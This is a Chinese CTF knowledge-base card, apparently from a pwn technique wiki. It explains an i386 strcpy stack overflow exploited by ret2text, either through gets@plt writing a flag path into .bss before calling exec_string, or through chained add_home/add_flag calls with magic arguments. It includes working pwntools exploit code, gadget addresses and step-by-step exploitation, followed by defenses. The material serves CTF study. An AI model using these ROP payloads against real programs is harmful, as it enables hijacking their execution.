---
id: binary-pwn-stack-ret2text-gets-bss-exec-string-magic-check-helper-call
title: i386 栈溢出 ret2text：用 gets@plt 把文件路径写入 .bss 全局串后接程序自带 exec_string 读 flag；或按魔数参数校验顺序调用 add_home/add_flag 拼路径
type: scenario
domain: binary
path: binary/pwn/stack
technique: stack-overflow-ret2text-gets-bss-exec-string-helper-call-magic-args
tags:
- pwn
- rop
- ret2text
- stack-overflow
- i386
- bss
- gets
- cdecl
- magic-argument
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1500
  verified_at: '2026-12-22T02:37:57+08:00'
  notes: 已对照原文核对：i386 strcpy 栈溢出偏移 0x70、NX 开启 ret2text；路线一 gets@plt 写 <binary>.bss+0x20 后再跳程序自带 exec_string（exp 中 offset=0x70、p32(gets)+p32(exec_string)+p32(bss+0x20)、第二次 sendline 路径 /home/.flag1）与原文 exp1 一致；路线二 add_home 需 0xDEADBEEF、pop ebp;ret 0x08048680、add_flag 需 0xCAFEBABE/0xABADF00D、pop edi;pop ebp;ret 0x0804867f、再 exec_string，与原文 exp2 一致。dedup 与 gets-bss-two-stage/ret2gets-bss-shellcode/ret2text-win 等卡区分成立。题名/比赛名/作者未入卡。
url: /docs/binary/pwn/stack/binary-pwn-stack-ret2text-gets-bss-exec-string-magic-check-helper-call/
draft: false
kb_aliases:
- ret2text 调用程序自带函数读 flag
- gets 写 .bss 调用 exec_string
- ROP 调 add_home add_flag 拼路径
- 参数校验函数 魔数参数 ROP 调用
- strcpy 溢出 0x70 字节 ROP
- 程序自带读 flag 函数 exec_string
---

## 一句话结论

i386 程序只有 strcpy 栈溢出（0x70 字节覆盖到返回地址）且 NX 开启、没有 system/libc 泄露时，可以直接 ROP 调程序自带的读文件输出函数 exec_string：把返回地址设为 gets@plt、其返回地址设为 exec_string、参数写成全局串地址（.bss+0x20），gets 读入的路径（如 /home/.flag1）正好落进 exec_string 读取的全局字符串；不用 gets 时，也可按魔数参数要求用 pop 链逐个调用程序自带的 add_home(0xDEADBEEF)、add_flag(0xCAFEBABE, 0xABADF00D) 拼出同一路径，再跳到 exec_string。

## 原理

- **溢出与偏移**：userfunction 里的 strcpy 不限制长度，填充 0x70 字节即可覆盖保存的返回地址（i386 下 4 字节 EIP），随后 ret 进入 ROP。
- **程序自带输出函数**：二进制中存在 exec_string，它读取 .bss 中某个全局字符串（位于 .bss+0x20 附近，初始为空）并按其中的路径输出/读取文件；从 add_home/add_flag 里的常量可看出 flag 路径是 /home/.flag1。
- **路线一：gets 写 bss + 函数返回地址复用**：payload = `'A'*0x70 + p32(gets@plt) + p32(exec_string) + p32(.bss+0x20)`。ret 进入 gets 时，栈上 [esp]=exec_string 成为 gets 的返回地址，[esp+4]=.bss+0x20 成为 gets 的 char* 参数；gets 把第二行输入（/home/.flag1）写进全局串后 ret 回 exec_string，exec_string 按该路径输出 flag。
- **路线二：按魔数校验逐参调用辅助函数**：add_home 只有在参数等于 0xDEADBEEF 时才向 &string 追加 `/home`；add_flag 要求两个参数分别为 0xCAFEBABE 与 0xABADF00D，才追加 `/.flag1`；两个函数依次调用后 string 变成 /home/.flag1，再跳 exec_string。i386 cdecl 参数在栈上，所以每段后接多弹栈 gadget 整理栈：如 `pop ebp; ret`（弹出 add_home 消耗的栈槽）与 `pop edi; pop ebp; ret`（弹出 add_flag 的两个参数），最后一个 ret 落到 exec_string。
- **为什么可行**：无 PIE、无 Canary 时函数地址与 .bss 地址固定；gets 是导入函数，PLT 项可直接调用；辅助函数只做参数魔数检查，不构成保护；strcpy 溢出发生在 NX 栈上，因此用 ROP 复用程序已有 .text 代码而非 shellcode。
- **细节**：原文 exp 里 `0x08048680`（pop ebp; ret）和 `0x0804867f`（pop edi; pop ebp; ret）是该二进制里的 gadget，换到别的编译产物需用 ROPgadget 重新找；原文 exp 的填充是 cyclic(0x6c)+cyclic(4) 即 0x70。

## 触发条件

- 32 位程序存在可覆盖返回地址的栈溢出（如 strcpy），无 PIE/无栈保护（或地址已知）。
- 程序自带能读/输出文件的函数（exec_string）或能拼接路径的辅助函数，其地址与全局串地址可静态确认。
- 程序导入 gets/read 等可向全局串写数据的函数，或辅助函数的参数校验只要求固定魔数。
- 题目 hint/字符串常量暴露 flag 路径。

## 利用步骤

1. 用 IDA/objdump 看 main 与 userfunction：确认 strcpy、溢出偏移（本例 0x70）、.bss 全局 string 地址（.bss+0x20）。
2. 找程序自带的输出函数（exec_string）与辅助函数（add_home、add_flag），确认参数校验值（0xDEADBEEF；0xCAFEBABE 与 0xABADF00D）与对 string 的拼接。
3. 路线一：构造 `payload = b'A'*0x70 + p32(gets_plt) + p32(exec_string) + p32(bss + 0x20)`；发送 payload 后再发 `/home/.flag1`；gets 把路径写进全局串并 ret 到 exec_string 输出 flag。
4. 路线二：用 ROPgadget 找 `pop ebp; ret` / `pop edi; pop ebp; ret` 等 gadget，拼 `溢出 + p32(add_home) + p32(pop_ret) + p32(0xDEADBEEF) + p32(add_flag) + p32(pop_pop_ret) + p32(0xCAFEBABE) + p32(0xABADF00D) + p32(exec_string)`。
5. 远程交互时先 recvuntil 提示再 sendline；读回 exec_string 的输出得到 flag。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
elf = ELF('./<binary>')
exec_string = elf.symbols['exec_string']
gets_plt = elf.symbols['gets']
bss = elf.bss() + 0x20

io = remote('<host>', <port>)
io.sendline(b'A'*0x70 + p32(gets_plt) + p32(exec_string) + p32(bss))
io.sendline(b'/home/.flag1')      # 路径由静态分析（add_home/add_flag 里的常量）得出
io.interactive()
```

路线二（gadget 地址为某一具体二进制示例，实际以自己目标为准）：

```python
pop_ebp_ret = 0x08048680       # pop ebp; ret
pop_edi_ebp_ret = 0x0804867f   # pop edi; pop ebp; ret
payload = b'A'*0x70
payload += p32(elf.symbols['add_home']) + p32(pop_ebp_ret) + p32(0xDEADBEEF)
payload += p32(elf.symbols['add_flag']) + p32(pop_edi_ebp_ret) + p32(0xCAFEBABE) + p32(0xABADF00D)
payload += p32(exec_string)
io.sendline(payload)
```

## 变体与关联

- **调用机制**：32 位多函数顺序调用与 pop 链吃栈参数的通用机制见 `binary-pwn-rop-x64-multicall-pop-rdi-pop-rsi-rdx-chain`；`gets@plt` 写 .bss 后接第二个函数的套路见 `binary-pwn-stack-ret2libc-no-binsh-gets-bss-two-stage`（该卡第二跳是 system@plt）。
- **ret2text 类**：`binary-pwn-stack-ret2text-win-plus-one-align`（直跳后门函数并修栈对齐）；`ctf-pwn-ret2gets-bss-shellcode-two-stage`（gets 写 bss shellcode 再跳 bss）。
- **变体**：若自带函数内部是 system(string)，gets 写 `cat /flag` 或 `/bin/sh` 即可；若无 gets，可换 read 但需 gadget 设三个参数；若程序自身有 `win`/后门函数，直接 ret2text 即可，不用拼路径。
- **边界**：PIE/Canary 开启或程序无自带文件读函数时，需要先泄露再走 libc 或纯 syscall ORW（如 `binary-pwn-stack-bss-pivot-write-gadget-chunked-orw`）。

## 检测与防御

- **编译**：开启 Canary/PIE/RELRO，禁止使用 strcpy/gets 等危险函数。
- **设计**：不要把「读 flag/读敏感文件」做成可直接调用的独立函数，也不要把校验逻辑简化成固定魔数参数；敏感操作应配合鉴权。
- **检测**：ROP 利用的典型特征是栈上连续出现函数地址与数据（如 strcpy 溢出后返回地址指向 PLT/非调用点）；可通过 Canary、PIE、CFI 与运行日志中的异常调用链监控。
- **CTF 场景**：当题目给出 NX + 自带 exec_string/read 函数时，优先考虑 ret2text 复用其代码。
